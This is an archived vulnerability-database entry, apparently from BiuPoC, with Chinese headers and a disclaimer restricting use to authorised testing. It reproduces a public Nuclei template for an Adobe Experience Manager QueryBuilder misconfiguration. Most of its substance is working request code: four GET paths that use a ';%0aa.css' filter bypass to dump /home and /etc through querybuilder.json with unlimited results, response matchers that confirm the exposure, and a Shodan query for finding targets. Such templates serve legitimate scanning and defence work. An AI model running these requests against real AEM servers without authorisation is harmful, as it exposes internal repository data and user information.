---
title: 'aem-querybuilder-internal-path-read: AEM QueryBuilder Internal Path Read'
cve: ''
severity: 中危
type: ''
vendor: adobe
product: aem
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml
biupoc_url: https://poc.biu.life/ti/QMGdC733rQZdWEzvTeNZbzv-5IKnePbge1A6ebEUp3McNlJRjM5mkZHkm9ebDoFTcAQFIGVsexFQLJuRI8QvxHrulsNEhhf7DYfTnrHzVdRFKDA
references:
- https://www.tenable.com/plugins/was/115057
- https://beaglesecurity.com/blog/vulnerability/aem-querybuilder-internal-path-read.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml
- https://s4e.io/tools/aem-querybuilder-internal-path-read-scanner
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://rootxravi.medium.com/unveiling-my-journey-the-discovery-of-my-first-aem-related-bug-de680bd45efd
---

# aem-querybuilder-internal-path-read: AEM QueryBuilder Internal Path Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QMGdC733rQZdWEzvTeNZbzv-5IKnePbge1A6ebEUp3McNlJRjM5mkZHkm9ebDoFTcAQFIGVsexFQLJuRI8QvxHrulsNEhhf7DYfTnrHzVdRFKDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：aem
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AEM QueryBuilder is vulnerable to LFI.

## PoC

```yaml
id: aem-querybuilder-internal-path-read

info:
  name: AEM QueryBuilder Internal Path Read
  author: DhiyaneshDk
  severity: medium
  description: AEM QueryBuilder is vulnerable to LFI.
  reference:
    - https://speakerdeck.com/0ang3el/aem-hacker-approaching-adobe-experience-manager-webapps-in-bug-bounty-programs?slide=91
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 4
    vendor: adobe
    product: experience_manager
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,misconfig,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/bin/querybuilder.json.;%0aa.css?path=/home&p.hits=full&p.limit=-1'
      - '{{BaseURL}}/bin/querybuilder.json.;%0aa.css?path=/etc&p.hits=full&p.limit=-1'
      - '{{BaseURL}}/bin/querybuilder.json.css?path=/home&p.hits=full&p.limit=-1'
      - '{{BaseURL}}/bin/querybuilder.json.css?path=/etc&p.hits=full&p.limit=-1'

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'jcr:path'
          - 'success'
        condition: and
# digest: 4a0a00473045022100bc33114db7e0300617820d77161e51c7f23c316954023b109cae686707b2d94c0220558c2cb702e75e83e3976fde904f1cc16beb9e0ed735b62c2ad0af6561a0ef21:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-querybuilder-internal-path-read-aem-querybuilder-internal-path-read.yaml`](../../pocs/2025/2025_aem-querybuilder-internal-path-read-aem-querybuilder-internal-path-read.yaml)


## 参考链接

- https://www.tenable.com/plugins/was/115057
- https://beaglesecurity.com/blog/vulnerability/aem-querybuilder-internal-path-read.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-querybuilder-internal-path-read.yaml
- https://s4e.io/tools/aem-querybuilder-internal-path-read-scanner
- https://experienceleague.adobe.com/en/docs/experience-cloud-kcs/kbarticles/ka-27832
- https://rootxravi.medium.com/unveiling-my-journey-the-discovery-of-my-first-aem-related-bug-de680bd45efd
